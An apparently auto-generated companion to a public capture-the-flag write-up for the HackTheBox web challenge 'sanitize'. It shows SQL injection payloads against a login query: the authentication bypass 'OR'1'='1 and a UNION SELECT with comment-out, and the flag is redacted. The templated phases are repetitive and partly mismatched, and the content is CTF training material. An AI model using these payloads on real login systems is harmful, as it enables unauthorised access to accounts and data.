# sanitize

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C7E00C1F66D285C3`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Challenges/Web/sanitize/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Challenges/Web/sanitize/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** CTF 11
**Difficulty:** easy

## Description

Public ctf 11 write-up for sanitize.

## Concept

Reproduce the documented solution for sanitize and recover the flag.

## Objective

Reproduce the documented solution for sanitize and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

sqlmap

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
select * from users where username = '123' AND password = '123';

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
select * from users where username = '123' AND password = '123';

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
'OR'1'='1

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
<REDACTED_FLAG>

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
username = 'UNION SELECT * FROM users --'
password = 1

payload = select * from users where username = ''UNION SELECT * FROM users --''AND password ='1';

--> payload = select * from users where username = '' UNION SELECT * FROM users

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Challenges/Web/sanitize/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Challenges/Web/sanitize/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
